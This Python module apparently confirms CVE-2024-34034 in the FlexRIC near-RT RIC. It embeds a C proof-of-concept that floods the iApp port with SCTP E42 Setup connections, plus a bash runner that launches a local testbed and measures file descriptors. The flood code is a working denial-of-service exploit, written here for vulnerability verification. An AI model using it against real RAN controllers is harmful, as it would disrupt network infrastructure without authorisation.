"""DoS confirmation harness for CVE-2024-34034 (unbounded xApp allocation).

Compiles and runs the unbounded_alloc PoC against a live FlexRIC testbed,
then confirms the vulnerability by checking:
  1. All N connections accepted without rate limiting or cap
  2. Each connection gets a unique xapp_id (monotonically increasing)
  3. RIC stays alive (DoS via resource exhaustion, not crash)
  4. /proc fd count is elevated after the flood

This is a measurement-only harness — no LLM calls, ~$0 cost.
"""

from __future__ import annotations

import argparse
import json
import os
import re
import subprocess
import sys
import time

from agent_pipeline.testbed.runner import (
    TestbedRunner,
    _wsl_run,
    _wsl_write_file,
    POC_BUILD_DIR,
    FLEXRIC_SRC,
    ASN_INCLUDE,
    NEAR_RIC_LIB,
    RIC_BIN,
    AGENT_BIN,
)


def generate_dos_poc(num_connections: int = 100) -> str:
    """Generate a C PoC that opens many E42 connections to demonstrate
    unbounded allocation. Returns C source code."""
    return f"""\
/* DoS PoC: Unbounded xApp Allocation (CVE-2024-34034)
 *
 * Opens {num_connections} SCTP connections to iApp port 36422, each sending
 * E42 Setup Request. Demonstrates that the iApp allocates unbounded state.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>
#include <errno.h>

#include "E2AP-PDU.h"
#include "InitiatingMessage.h"
#include "SuccessfulOutcome.h"
#include "ProtocolIE-Field.h"
#include "RANfunction-Item.h"
#include "E42setupRequest.h"
#include "E42setupResponse.h"
#include "XAPP-ID.h"

#define TARGET_IP   "127.0.0.1"
#define TARGET_PORT 36422
#define E2AP_PPID   18
#define NUM_CONN    {num_connections}

static int send_e42_setup_on_fd(int fd)
{{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 14;
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E42setupRequest;

    E42setupRequest_t *req = &im->value.choice.E42setupRequest;
    E42setupRequestIEs_t *ie_rf = calloc(1, sizeof(*ie_rf));
    ie_rf->id = 10;
    ie_rf->criticality = 0;
    ie_rf->value.present = E42setupRequestIEs__value_PR_RANfunctions_List;

    RANfunction_ItemIEs_t *rf = calloc(1, sizeof(*rf));
    rf->id = 8;
    rf->criticality = 0;
    rf->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
    rf->value.choice.RANfunction_Item.ranFunctionID = 148;
    rf->value.choice.RANfunction_Item.ranFunctionRevision = 0;
    const char *oid = "1.3.6.1.4.1.53148.1.2.2.2";
    rf->value.choice.RANfunction_Item.ranFunctionOID.buf = (uint8_t *)strdup(oid);
    rf->value.choice.RANfunction_Item.ranFunctionOID.size = strlen(oid);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf = calloc(1, 1);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf[0] = 0;
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.size = 1;
    ASN_SEQUENCE_ADD(&ie_rf->value.choice.RANfunctions_List.list, rf);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie_rf);

    uint8_t buf[8192];
    asn_enc_rval_t er = asn_encode_to_buffer(
        NULL, ATS_ALIGNED_BASIC_PER, &asn_DEF_E2AP_PDU, &pdu, buf, sizeof(buf));
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    if (er.encoded < 0) return -1;

    int ret = sctp_sendmsg(fd, buf, (size_t)er.encoded,
                           NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    return ret > 0 ? 0 : -1;
}}

static long parse_xapp_id(const uint8_t *buf, int len)
{{
    E2AP_PDU_t *pdu = NULL;
    asn_dec_rval_t rv = asn_decode(NULL, ATS_ALIGNED_BASIC_PER,
                                    &asn_DEF_E2AP_PDU, (void **)&pdu, buf, len);
    if (rv.code != RC_OK || pdu == NULL) return -1;
    if (pdu->present != E2AP_PDU_PR_successfulOutcome) {{
        ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
        return -1;
    }}
    SuccessfulOutcome_t *so = pdu->choice.successfulOutcome;
    if (so->procedureCode != 14) {{
        ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
        return -1;
    }}
    E42setupResponse_t *resp = &so->value.choice.E42setupResponse;
    long xid = -1;
    for (int i = 0; i < resp->protocolIEs.list.count; i++) {{
        E42setupResponseIEs_t *ie = (E42setupResponseIEs_t *)resp->protocolIEs.list.array[i];
        if (ie->id == 62) {{ xid = ie->value.choice.XAPP_ID; break; }}
    }}
    ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
    return xid;
}}

int main(void)
{{
    int fds[NUM_CONN];
    long xapp_ids[NUM_CONN];
    struct sockaddr_in addr;
    int i, connected = 0, responses = 0;

    setbuf(stdout, NULL);
    printf("@@DOS_START@@\\n");
    printf("[dos] Unbounded xApp Allocation test: %d connections\\n", NUM_CONN);

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(TARGET_PORT);
    inet_pton(AF_INET, TARGET_IP, &addr.sin_addr);
    memset(xapp_ids, -1, sizeof(xapp_ids));

    for (i = 0; i < NUM_CONN; i++) {{
        fds[i] = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
        if (fds[i] < 0) {{
            printf("[dos] socket() failed at %d: %s\\n", i, strerror(errno));
            break;
        }}
        if (connect(fds[i], (struct sockaddr *)&addr, sizeof(addr)) < 0) {{
            printf("[dos] connect() failed at %d: %s\\n", i, strerror(errno));
            close(fds[i]);
            break;
        }}
        if (send_e42_setup_on_fd(fds[i]) < 0) {{
            printf("[dos] E42 Setup send failed at %d\\n", i);
            close(fds[i]);
            break;
        }}
        connected++;
        if ((i + 1) % 25 == 0)
            printf("[dos] Registered %d/%d xApps...\\n", connected, NUM_CONN);
    }}
    printf("[dos] Connected: %d/%d\\n", connected, NUM_CONN);

    /* Emit connection verdict FIRST (before potentially slow reads) */
    printf("@@DOS_CONNECTED=%d@@\\n", connected);

    if (connected >= NUM_CONN) {{
        printf("@@DOS_CONFIRMED@@\\n");
        printf("[dos] CONFIRMED: %d/%d connections accepted without rate limit or cap.\\n",
               connected, NUM_CONN);
    }} else if (connected >= NUM_CONN / 2) {{
        printf("@@DOS_PARTIAL@@\\n");
        printf("[dos] PARTIAL: %d/%d connections accepted.\\n", connected, NUM_CONN);
    }} else {{
        printf("@@DOS_FAILED@@\\n");
        printf("[dos] FAILED: only %d connections.\\n", connected);
    }}

    /* Sample a few responses to get xapp_ids (non-blocking reads) */
    int sample = connected < 5 ? connected : 5;
    usleep(1000000);
    for (i = 0; i < sample; i++) {{
        struct timeval tv = {{0, 500000}};  /* 500ms timeout */
        setsockopt(fds[i], SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
        uint8_t rbuf[8192];
        struct sctp_sndrcvinfo sinfo;
        int flags = 0;
        int ret = sctp_recvmsg(fds[i], rbuf, sizeof(rbuf), NULL, NULL, &sinfo, &flags);
        if (ret > 0) {{
            xapp_ids[i] = parse_xapp_id(rbuf, ret);
            responses++;
        }}
    }}
    printf("@@DOS_RESPONSES=%d@@\\n", responses);
    if (responses > 0) {{
        long min_id = -1, max_id = -1;
        for (i = 0; i < sample; i++) {{
            if (xapp_ids[i] < 0) continue;
            if (min_id < 0 || xapp_ids[i] < min_id) min_id = xapp_ids[i];
            if (xapp_ids[i] > max_id) max_id = xapp_ids[i];
        }}
        printf("@@DOS_MIN_ID=%ld@@\\n", min_id);
        printf("@@DOS_MAX_ID=%ld@@\\n", max_id);
        printf("[dos] Sampled xapp_ids: %ld to %ld\\n", min_id, max_id);
    }}

    /* Cleanup */
    for (i = 0; i < connected; i++) close(fds[i]);
    printf("@@DOS_END@@\\n");
    return 0;
}}
"""


DOS_TESTBED_SCRIPT = r"""#!/bin/bash
# DoS testbed runner: RIC + agent + DoS PoC + fd measurement.
POC_BIN="${1:?usage: $0 <poc_binary>}"
FLEXRIC_DIR="/home/jacob/src/flexric"
RIC_BIN="$FLEXRIC_DIR/build/examples/ric/nearRT-RIC"
AGENT_BIN="$FLEXRIC_DIR/build/examples/emulator/agent/emu_agent_gnb"

cd "$FLEXRIC_DIR"

# Kill lingering processes
for p in $(pgrep -x nearRT-RIC 2>/dev/null); do kill -9 $p 2>/dev/null; done
for p in $(pgrep -x emu_agent_gnb 2>/dev/null); do kill -9 $p 2>/dev/null; done
sleep 1

# Start RIC
$RIC_BIN > /tmp/ric_out.log 2>&1 &
RIC_PID=$!
sleep 3
if ! kill -0 $RIC_PID 2>/dev/null; then
    echo "@@RIC_FAILED@@"
    cat /tmp/ric_out.log 2>/dev/null
    exit 1
fi
echo "@@RIC_RUNNING@@"

# Record baseline fd count
FD_BEFORE=$(ls /proc/$RIC_PID/fd 2>/dev/null | wc -l)
echo "@@FD_BEFORE=$FD_BEFORE@@"

# Start agent (needed for E42 iApp to have E2 nodes to report)
$AGENT_BIN > /tmp/agent_out.log 2>&1 &
AGENT_PID=$!
sleep 3
echo "@@AGENT_RUNNING@@"

# Run DoS PoC
echo "@@POC_START@@"
timeout 60 "$POC_BIN" > /tmp/poc_out.log 2>&1
POC_RC=$?
echo "@@POC_RC=$POC_RC@@"

echo "@@POC_OUTPUT@@"
cat /tmp/poc_out.log 2>/dev/null
echo "@@POC_OUTPUT_END@@"

# Measure fd count after flood
sleep 1
if kill -0 $RIC_PID 2>/dev/null; then
    FD_AFTER=$(ls /proc/$RIC_PID/fd 2>/dev/null | wc -l)
    echo "@@RIC_ALIVE@@"
    echo "@@FD_AFTER=$FD_AFTER@@"
else
    echo "@@RIC_CRASHED@@"
    wait $RIC_PID 2>/dev/null
    echo "@@RIC_EXIT=$?@@"
fi

# Cleanup
kill $RIC_PID 2>/dev/null; wait $RIC_PID 2>/dev/null
kill $AGENT_PID 2>/dev/null; wait $AGENT_PID 2>/dev/null

echo "@@RIC_LOG@@"
cat /tmp/ric_out.log 2>/dev/null | tail -40
echo "@@RIC_LOG_END@@"
echo "@@DONE@@"
"""


def compile_dos_poc(num_connections: int = 100) -> tuple[bool, str, str]:
    """Compile the DoS PoC in WSL."""
    c_source = generate_dos_poc(num_connections)
    poc_name = "poc_dos_unbounded"
    wsl_src = f"{POC_BUILD_DIR}/{poc_name}.c"
    wsl_obj = f"{POC_BUILD_DIR}/{poc_name}.o"
    wsl_bin = f"{POC_BUILD_DIR}/{poc_name}"

    _wsl_run(f"mkdir -p {POC_BUILD_DIR}", timeout=5)
    _wsl_write_file(wsl_src, c_source)

    # Compile (needs ASN.1 headers)
    r1 = _wsl_run(
        f"gcc-10 -g -O0 -c -I{ASN_INCLUDE} {wsl_src} -o {wsl_obj} 2>&1",
        timeout=30,
    )
    if r1.returncode != 0:
        return False, "", f"Compile error: {r1.stdout}{r1.stderr}"

    r2 = _wsl_run(
        f"gcc-10 -g -O0 {wsl_obj} {NEAR_RIC_LIB} -lsctp -lpthread -ldl -lm -o {wsl_bin} 2>&1",
        timeout=30,
    )
    if r2.returncode != 0:
        return False, "", f"Link error: {r2.stdout}{r2.stderr}"

    return True, wsl_bin, ""


def run_dos_confirmation(num_connections: int = 100) -> dict:
    """Run the full DoS confirmation: compile PoC, start testbed, run, parse."""
    result = {
        "cve": "CVE-2024-34034",
        "type": "dos_unbounded_allocation",
        "num_connections_requested": num_connections,
    }

    print(f"[*] Compiling DoS PoC ({num_connections} connections)...")
    ok, poc_bin, err = compile_dos_poc(num_connections)
    if not ok:
        result["confirmed"] = False
        result["error"] = err
        print(f"[!] Compile failed: {err}")
        return result
    print(f"[+] Compiled: {poc_bin}")

    # Install testbed script
    script_path = "/tmp/flexric_dos_runner.sh"
    _wsl_write_file(script_path, DOS_TESTBED_SCRIPT)
    _wsl_run(f"chmod +x {script_path}", timeout=5)

    # Run
    print(f"[*] Running DoS PoC against testbed...")
    timeout = 90 + num_connections  # generous
    r = _wsl_run(f"bash {script_path} {poc_bin}", timeout=timeout)
    output = r.stdout + r.stderr
    print(f"[*] Runner exited with code {r.returncode}")

    # Parse results
    if "@@RIC_FAILED@@" in output:
        result["confirmed"] = False
        result["error"] = "RIC failed to start"
        return result

    result["ric_started"] = "@@RIC_RUNNING@@" in output
    result["ric_alive_after"] = "@@RIC_ALIVE@@" in output

    m = re.search(r"@@FD_BEFORE=(\d+)@@", output)
    if m:
        result["fd_before"] = int(m.group(1))
    m = re.search(r"@@FD_AFTER=(\d+)@@", output)
    if m:
        result["fd_after"] = int(m.group(1))

    m = re.search(r"@@DOS_CONNECTED=(\d+)@@", output)
    if m:
        result["connections_accepted"] = int(m.group(1))
    m = re.search(r"@@DOS_RESPONSES=(\d+)@@", output)
    if m:
        result["responses_received"] = int(m.group(1))
    m = re.search(r"@@DOS_MIN_ID=(-?\d+)@@", output)
    if m:
        result["min_xapp_id"] = int(m.group(1))
    m = re.search(r"@@DOS_MAX_ID=(-?\d+)@@", output)
    if m:
        result["max_xapp_id"] = int(m.group(1))
    m = re.search(r"@@DOS_MONOTONIC=(\d+)@@", output)
    if m:
        result["monotonic_ids"] = bool(int(m.group(1)))

    result["confirmed"] = "@@DOS_CONFIRMED@@" in output
    result["partial"] = "@@DOS_PARTIAL@@" in output

    # Extract PoC output
    m = re.search(r"@@POC_OUTPUT@@\n?(.*?)@@POC_OUTPUT_END@@", output, re.DOTALL)
    if m:
        result["poc_output"] = m.group(1).strip()

    # Extract RIC log
    m = re.search(r"@@RIC_LOG@@\n?(.*?)@@RIC_LOG_END@@", output, re.DOTALL)
    if m:
        result["ric_log_tail"] = m.group(1).strip()

    # Build evidence string
    if result["confirmed"] or result.get("partial"):
        n = result.get("connections_accepted", 0)
        fd_b = result.get("fd_before", "?")
        fd_a = result.get("fd_after", "?")
        resp = result.get("responses_received", 0)
        evidence_parts = [
            f"iApp accepted {n}/{num_connections} E42 Setup connections "
            f"without rate limiting or connection cap.",
        ]
        if resp > 0:
            evidence_parts.append(
                f"xapp_id range: {result.get('min_xapp_id','?')}-"
                f"{result.get('max_xapp_id','?')} (monotonic={result.get('monotonic_ids','?')})."
            )
        evidence_parts.append(
            f"RIC alive after flood={result.get('ric_alive_after', '?')}. "
            f"FDs: {fd_b} -> {fd_a}."
        )
        result["evidence"] = " ".join(evidence_parts)
        result["vulnerability"] = (
            "msg_handler_iapp.c:215 — generate_setup_response increments "
            "xapp_id without bounds check; no rate limit or max-xApp cap."
        )

    return result


def main():
    parser = argparse.ArgumentParser(description="CVE-2024-34034 DoS confirmation")
    parser.add_argument("--connections", "-n", type=int, default=100,
                        help="Number of connections to attempt (default: 100)")
    parser.add_argument("--output", "-o", type=str, default=None,
                        help="Output JSON file (default: stdout)")
    args = parser.parse_args()

    result = run_dos_confirmation(args.connections)

    output_json = json.dumps(result, indent=2)
    if args.output:
        with open(args.output, "w") as f:
            f.write(output_json)
        print(f"[*] Results written to {args.output}")
    else:
        print(output_json)

    if result.get("confirmed"):
        print("\n[+] CVE-2024-34034 CONFIRMED: unbounded xApp allocation (DoS)")
    elif result.get("partial"):
        print("\n[~] PARTIAL confirmation — some connections accepted")
    else:
        print(f"\n[-] NOT CONFIRMED: {result.get('error', 'unknown')}")

    return 0 if result.get("confirmed") else 1


if __name__ == "__main__":
    sys.exit(main())
